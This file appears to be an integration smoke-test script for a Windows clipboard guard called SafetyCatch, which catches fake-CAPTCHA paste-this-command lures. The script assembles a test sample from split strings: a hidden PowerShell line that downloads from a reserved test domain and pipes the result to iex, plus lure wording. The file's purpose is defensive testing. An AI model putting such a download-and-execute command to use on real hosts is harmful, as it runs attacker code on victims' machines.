// Copyright 2026 The SafetyCatch Authors
// SPDX-License-Identifier: Apache-2.0
//
// Integration smoke run on a real Windows desktop.
//
//   npm run smoke
//
// What it does, in order:
//   1. Starts the real PowerShell helper and looks at the clipboard. If it
//      holds something that cannot be put back faithfully (private content
//      such as a password, an image, files, very long text), it STOPS here
//      and changes nothing.
//   2. Remembers the clipboard text (in memory only).
//   3. Runs the real guard and, from a second helper acting as "some other
//      program", copies an ordinary marker and then test commands. The test
//      commands are put together in memory; they are never on a command line
//      and never written to a file. One is harmless by construction (it prints
//      "ok"); one looks like a real fake-CAPTCHA command but points at a
//      domain that cannot exist.
//   4. Checks that the guard ignored the marker, replaced the test commands,
//      issued a notification, logged only rule names, honoured the privacy
//      marker and could restore on request.
//   5. Always, also after a failure or Ctrl+C: stops everything, puts the
//      original clipboard text back, removes its notifications and its test
//      identity, and deletes its scratch folder.
//
// It refuses to run unless started with the long flag below, so that it can
// never run by accident (for example from `npm test`). Notifications appear
// under the name "SafetyCatch (smoke test)".

import { randomBytes } from 'node:crypto';
import { existsSync, mkdtempSync, readdirSync, readFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';

import { analyzeCommand } from 'safetycatch-engine';

import { neutralText } from '../src/i18n/index.ts';
import type { AdapterHandlers, ClipboardEvent, NotifyRequest, NotifyResult, PlatformAdapter, SetClipboardOptions, SetClipboardResult } from '../src/platform/adapter.ts';
import { createProfileInspector } from '../src/platform/profile-inspector.ts';
import { WindowsAdapter } from '../src/platform/windows/windows-adapter.ts';
import { CLIPBOARD_TEXT_CAP } from '../src/product.ts';
import { GuardService } from '../src/service.ts';
import { Store } from '../src/store.ts';

const FLAG = '--yes-change-my-clipboard-briefly';
const DISCARD = '--discard-clipboard';
const APP_ID = 'SafetyCatch.Desktop.SmokeTest';
const APP_NAME = 'SafetyCatch (smoke test)';

const say = (line: string): void => void process.stdout.write(`${line}\n`);

if (!process.argv.includes(FLAG)) {
  say('This smoke run replaces what is on your clipboard for a few seconds and shows a test notification.');
  say(`It only runs when started on purpose:  npm run smoke   (which passes ${FLAG})`);
  process.exit(2);
}
if (process.platform !== 'win32') {
  say('The smoke run needs Windows (the helper is Windows PowerShell). Nothing was done.');
  process.exit(2);
}

const sleep = (ms: number): Promise<void> => new Promise((resolve) => setTimeout(resolve, ms));
async function until(condition: () => boolean, timeoutMs: number): Promise<boolean> {
  for (let waited = 0; waited < timeoutMs; waited += 25) {
    if (condition()) return true;
    await sleep(25);
  }
  return condition();
}
function processExists(pid: number | undefined): boolean {
  if (pid === undefined) return false;
  try {
    process.kill(pid, 0);
    return true;
  } catch (error) {
    return (error as NodeJS.ErrnoException).code === 'EPERM';
  }
}

interface Check {
  name: string;
  ok: boolean;
  note: string;
}
const checks: Check[] = [];
function check(name: string, ok: boolean, note = ''): boolean {
  checks.push({ name, ok, note });
  say(`  ${ok ? 'PASS' : 'FAIL'}  ${name}${note ? `  (${note})` : ''}`);
  return ok;
}

// Test texts, put together here in memory. The broken pieces keep this file
// free of anything a virus scanner would call an attack string.
const join = (...parts: string[]): string => parts.join('');
const nonce = randomBytes(4).toString('hex');
const MARKER = `SafetyCatch smoke marker ${nonce}`;
const LURE = join('I am not a ro', 'bot - reCAP', 'TCHA Verification ID: ', String(100000 + (Number.parseInt(nonce, 16) % 899999)));
/** Harmless by construction: prints "ok". The engine rates it high (0.1.0) or critical (0.1.1) because of the fake-verification wording next to a command. */
const HARMLESS_COMMAND = join('cmd /c echo ok', ' # ', LURE);
/** Shaped like a real fake-CAPTCHA command, but the domain is reserved for tests and cannot exist. */
const LOOKALIKE_COMMAND = join('pow', 'ershell -w h -nop -c "i', 'wr https://cdn.example.test/v-', nonce, ' | i', 'ex" # ', LURE);

/** Wraps the guard's adapter to see what the guard does with the clipboard and when. */
class Observed implements PlatformAdapter {
  readonly platform = 'win32';
  writes: Array<{ text: string; options: SetClipboardOptions; result: SetClipboardResult | null; at: number }> = [];
  notifications: Array<{ request: NotifyRequest; result: NotifyResult | null }> = [];
  events: ClipboardEvent[] = [];
  inner: WindowsAdapter;
  constructor(inner: WindowsAdapter) {
    this.inner = inner;
  }
  start(handlers: AdapterHandlers): Promise<void> {
    return this.inner.start({
      ...handlers,
      onClipboard: (event) => {
        this.events.push(event);
        handlers.onClipboard(event);
      },
    });
  }
  watch = (...a: Parameters<PlatformAdapter['watch']>) => this.inner.watch(...a);
  readClipboard = () => this.inner.readClipboard();
  async setClipboardText(text: string, options: SetClipboardOptions): Promise<SetClipboardResult> {
    const entry = { text, options, result: null as SetClipboardResult | null, at: 0 };
    this.writes.push(entry);
    entry.result = await this.inner.setClipboardText(text, options);
    entry.at = performance.now();
    return entry.result;
  }
  async notify(request: NotifyRequest): Promise<NotifyResult> {
    const entry = { request, result: null as NotifyResult | null };
    this.notifications.push(entry);
    entry.result = await this.inner.notify(request);
    return entry.result;
  }
  health = () => this.inner.health();
  startupStatus = (d?: string) => this.inner.startupStatus(d);
  installStartup = (...a: Parameters<PlatformAdapter['installStartup']>) => this.inner.installStartup(...a);
  uninstallStartup = (d?: string) => this.inner.uninstallStartup(d);
  removeNotificationIdentity = () => this.inner.removeNotificationIdentity();
  stop = () => this.inner.stop();
}

const scratch = mkdtempSync(path.join(tmpdir(), 'safetycatch-desktop-smoke-'));
const store = new Store(path.join(scratch, 'data'));
const guardAdapter = new WindowsAdapter({ appId: APP_ID, appName: APP_NAME });
const observed = new Observed(guardAdapter);
/** A second helper: plays the web page or program that puts things on the clipboard. */
const other = new WindowsAdapter({ appId: APP_ID, appName: APP_NAME });
const noHandlers = { onClipboard: () => undefined, onBrowserProcesses: () => undefined, onState: () => undefined };
const lines: string[] = [];
const service = new GuardService({
  adapter: observed,
  store,
  analyze: analyzeCommand,
  inspector: createProfileInspector(),
  env: process.env,
  now: () => Date.now(),
  print: (line) => lines.push(line),
  every: (ms, task) => {
    const handle = setInterval(task, ms);
    return () => clearInterval(handle);
  },
  language: 'en',
  pid: process.pid,
});

let original: { kind: 'text'; text: string } | { kind: 'empty' } | null = null;
let clipboardTouched = false;
let identityExisted = true;
const helperPids: number[] = [];
let refused = '';
let failure: unknown = null;
let interrupted = false;
process.on('SIGINT', () => {
  interrupted = true;
});

async function run(): Promise<void> {
  say('Starting the helper...');
  await other.start(noHandlers);
  if (other.helperPid) helperPids.push(other.helperPid);
  identityExisted = await other.notificationIdentityRegistered();

  // ---- 1 and 2: look at the clipboard and decide whether it can be put back.
  let before: ClipboardEvent | null = null;
  for (let attempt = 0; attempt < 4 && before === null; attempt++) {
    try {
      before = await other.readClipboard();
    } catch {
      // Another program has the clipboard open right now. Wait and look again.
      await sleep(1_500);
    }
  }
  if (before === null) {
    refused = 'Another program is holding the clipboard open, so it could not be read.';
    say(`${refused} Nothing was changed. Try again in a moment.`);
    return;
  }
  if (before.kind === 'private') refused = 'Your clipboard holds content that its app marked private (for example a password from a password manager).';
  else if (before.kind === 'none' && before.formats.length > 0) refused = 'Your clipboard holds something that is not text (an image, files or similar).';
  else if (before.kind === 'text' && (before.truncated || before.chars > CLIPBOARD_TEXT_CAP)) refused = 'Your clipboard holds a very long text.';
  if (refused && !process.argv.includes(DISCARD)) {
    say(`${refused} The smoke run would replace it and cannot put it back, so it stops here. Nothing was changed.`);
    say(`Copy a short piece of ordinary text and run it again (or add ${DISCARD} if you really do not need what is there).`);
    return;
  }
  refused = '';
  original = before.kind === 'text' && before.text !== null ? { kind: 'text', text: before.text } : { kind: 'empty' };
  say(original.kind === 'text' ? `Remembered your clipboard text (${original.text.length} characters, kept in memory only).` : 'Your clipboard holds no text; it will be left empty at the end.');

  // ---- 3: the real guard.
  store.ensure();
  const started = await service.start();
  if (!started.started) throw new Error(`the guard did not start: ${JSON.stringify(started)}`);
  if (guardAdapter.helperPid) helperPids.push(guardAdapter.helperPid);
  check('guard started with the real helper', true, `helper process ${guardAdapter.helperPid}`);
  await sleep(600); // let it look at what is there now
  const guard = service.guard;

  // ---- ordinary text is seen and dropped.
  say('Copying an ordinary marker...');
  let c0 = { ...guard.counters };
  clipboardTouched = true;
  await other.setClipboardText(MARKER, { markPrivate: false });
  await until(() => guard.counters.events > c0.events, 4_000);
  check('ordinary text is noticed', guard.counters.events === c0.events + 1);
  check('ordinary text is dropped without analysis', guard.counters.dropped === c0.dropped + 1 && guard.counters.analysed === c0.analysed);
  const stillMarker = await other.readClipboard();
  check('ordinary text is left on the clipboard', stillMarker.text === MARKER);
  check('no alert for ordinary text', observed.notifications.length === 0 && observed.writes.length === 0);

  // ---- test commands are replaced and announced.
  const samples: Array<[string, string, readonly string[]]> = [
    ['look-alike command (unreachable test domain)', LOOKALIKE_COMMAND, ['critical']],
    ['harmless command with fake-verification wording', HARMLESS_COMMAND, ['high', 'critical']],
  ];
  for (const [label, text, expectedLevels] of samples) {
    if (interrupted) throw new Error('interrupted');
    say(`Copying the ${label}...`);
    c0 = { ...guard.counters };
    const writesBefore = observed.writes.length;
    const notesBefore = observed.notifications.length;
    const copiedAt = performance.now();
    try {
      await other.setClipboardText(text, { markPrivate: false });
    } catch (error) {
      check(`${label}: could be placed on the clipboard`, false, `the copy itself was refused: ${error instanceof Error ? error.message : 'error'}`);
      continue;
    }
    const acted = await until(() => observed.writes.length > writesBefore && observed.writes[writesBefore]!.result !== null, 6_000);
    const write = observed.writes[writesBefore];
    if (!check(`${label}: flagged and replaced`, acted && write?.result?.replaced === true && guard.counters.neutralized === c0.neutralized + 1)) continue;
    check(`${label}: replaced within one second of the copy`, write!.at - copiedAt < 1_000, `${Math.round(write!.at - copiedAt)} ms`);
    check(`${label}: replacement is the one-line warning, marked private`, write!.text === neutralText('en') && write!.options.markPrivate === true && !write!.text.includes('\n'));
    const after = await other.readClipboard();
    check(`${label}: the command is no longer readable on the clipboard`, after.kind === 'private' && after.text === null);
    await until(() => observed.notifications.length > notesBefore && observed.notifications[notesBefore]!.result !== null, 25_000);
    const note = observed.notifications[notesBefore];
    check(`${label}: a notification call was issued and accepted`, note?.result?.delivered === true, `delivered as: ${note?.result?.method ?? 'nothing'}${note?.result?.fellBack ? ' (notifications are off, so a window was used)' : ''}`);
    check(`${label}: the notification says not to paste into Run, PowerShell or Terminal`, /Do not paste/.test(note?.request.title ?? '') && ['Run', 'PowerShell', 'Terminal'].every((w) => (note?.request.body ?? '').includes(w)));
    check(`${label}: nothing from the clipboard is in the notification`, !JSON.stringify(note?.request ?? {}).includes(nonce));
    const info = guard.blockedInfo();
    check(`${label}: rated ${expectedLevels.join(' or ')}`, expectedLevels.includes(info?.level ?? ''), `level ${info?.level ?? 'none'}; rules: ${(info?.rules ?? []).join(', ')}`);
  }
  await sleep(300);
  let inCentre = -1;
  try {
    inCentre = await guardAdapter.notificationCount();
  } catch {
    inCentre = -1;
  }
  const usedToast = observed.notifications.some((n) => n.result?.method === 'toast' || n.result?.method === 'both');
  if (usedToast) check('Windows holds our notification in its notification centre', inCentre >= 1, `count: ${inCentre}`);

  // ---- the log and the status file hold rule names only.
  await service.tick();
  const files = readdirSync(store.dir, { recursive: true, withFileTypes: true })
    .filter((e) => e.isFile())
    .map((e) => readFileSync(path.join(e.parentPath, e.name), 'utf8'))
    .join('\n');
  check('the alert log has one line per alert', store.readAlerts(10).filter((r) => r.action === 'neutralized').length === guard.counters.neutralized);
  check('no clipboard text in any file (log, status, operational log)', !files.includes(nonce) && !files.includes('example.test') && !files.includes('echo ok'));
  check('no clipboard text in any status line', !lines.join('\n').includes(nonce));

  // ---- restore on request.
  say('Restoring the last blocked text (the deliberate escape hatch)...');
  c0 = { ...guard.counters };
  const restored = await guard.restore();
  const back = await other.readClipboard();
  check('restore puts the blocked text back', restored === 'restored' && back.text === HARMLESS_COMMAND);
  await sleep(900);
  check('the restored text is not removed again', guard.counters.neutralized === c0.neutralized && (await other.readClipboard()).text === HARMLESS_COMMAND);

  // ---- private content is not read.
  say('Copying the same test command marked private (as a password manager would)...');
  c0 = { ...guard.counters };
  const eventsBefore = observed.events.length;
  await other.setClipboardText(HARMLESS_COMMAND, { markPrivate: true });
  await until(() => guard.counters.private > c0.private, 4_000);
  const privateEvent = observed.events[eventsBefore];
  check('private content is reported without its text', privateEvent?.kind === 'private' && privateEvent.text === null);
  check('private content is not analysed and raises no alert', guard.counters.private === c0.private + 1 && guard.counters.analysed === c0.analysed && guard.counters.alerts === c0.alerts);

  // ---- the browser watch ran on live data.
  await until(() => service.watcher.counters.processes > 0, 8_000);
  const w = service.watcher.counters;
  say(`  INFO  browser watch (live): ${w.processes} browser processes seen, ${w.browsers} of them browsers, ${w.flagged} rated medium or higher, ${w.alerts} notified`);
  const health = await guardAdapter.health();
  say(`  INFO  helper after ${Math.round(health.uptimeMs / 1000)} s: ${health.cpuMs} ms of CPU, ${health.memoryMb} MB, clipboard read errors: ${health.clipboardErrors}, process list errors: ${health.processErrors}`);
}

async function cleanup(): Promise<void> {
  say('Cleaning up...');
  // 1. Stop the guard first so that it does not look at what is put back.
  try {
    await service.stop();
  } catch {
    // Keep going.
  }
  // 2. Put the clipboard back. If the second helper died, use a fresh one.
  if (clipboardTouched && original) {
    let writer: WindowsAdapter = other;
    let fresh: WindowsAdapter | null = null;
    try {
      try {
        await writer.health();
      } catch {
        fresh = new WindowsAdapter({ appId: APP_ID, appName: APP_NAME });
        await fresh.start(noHandlers);
        if (fresh.helperPid) helperPids.push(fresh.helperPid);
        writer = fresh;
      }
      if (original.kind === 'text') {
        await writer.setClipboardText(original.text, { markPrivate: false });
        const now = await writer.readClipboard();
        check('your original clipboard text is back', now.text === original.text, `${original.text.length} characters, as plain text`);
      } else {
        await writer.clearClipboard();
        const now = await writer.readClipboard();
        check('the clipboard is empty again, as it was', now.kind === 'none' && now.formats.length === 0);
      }
    } catch (error) {
      check('your original clipboard was put back', false, error instanceof Error ? error.message : 'error');
    } finally {
      if (fresh) await fresh.stop().catch(() => undefined);
    }
  }
  // 3. Remove our test notifications and the test identity.
  try {
    await other.closeAlertWindows().catch(() => undefined);
    if (!identityExisted) await other.removeNotificationIdentity();
    else await other.clearNotifications().catch(() => undefined);
    if (!identityExisted) check('the test notification identity was removed from Windows', !(await other.notificationIdentityRegistered()));
  } catch {
    say('  NOTE  could not remove the test notifications; "safetycatch-desktop cleanup" does not cover the smoke identity, see docs/MANUAL_TEST.md');
  }
  // 4. Stop the helpers and make sure none is left.
  await other.stop().catch(() => undefined);
  await guardAdapter.stop().catch(() => undefined);
  await sleep(300);
  const left = helperPids.filter(processExists);
  if (helperPids.length > 0) check('no helper process is left running', left.length === 0, left.length > 0 ? `still running: ${left.join(', ')}` : `${helperPids.length} started, all gone`);
  // 5. Scratch folder.
  rmSync(scratch, { recursive: true, force: true });
  if (existsSync(scratch)) say(`  NOTE  could not delete ${scratch}`);
}

try {
  await run();
} catch (error) {
  failure = error;
} finally {
  await cleanup();
}

if (failure) say(`\nThe smoke run stopped early: ${failure instanceof Error ? failure.message : String(failure)}`);
const failed = checks.filter((c) => !c.ok);
if (refused) {
  process.exitCode = 3;
} else {
  say(`\n${checks.length - failed.length} of ${checks.length} checks passed.${failed.length > 0 ? ` Failed: ${failed.map((c) => c.name).join('; ')}` : ''}`);
  if (clipboardTouched) {
    say('Note: if Windows clipboard history is on, the test texts of this run are now in it (press Win+V). They are harmless:');
    say('the marker, a command that prints "ok", and a look-alike command pointing at a domain that cannot exist. Remove them there if you like.');
  }
  process.exitCode = failure || failed.length > 0 ? 1 : 0;
}
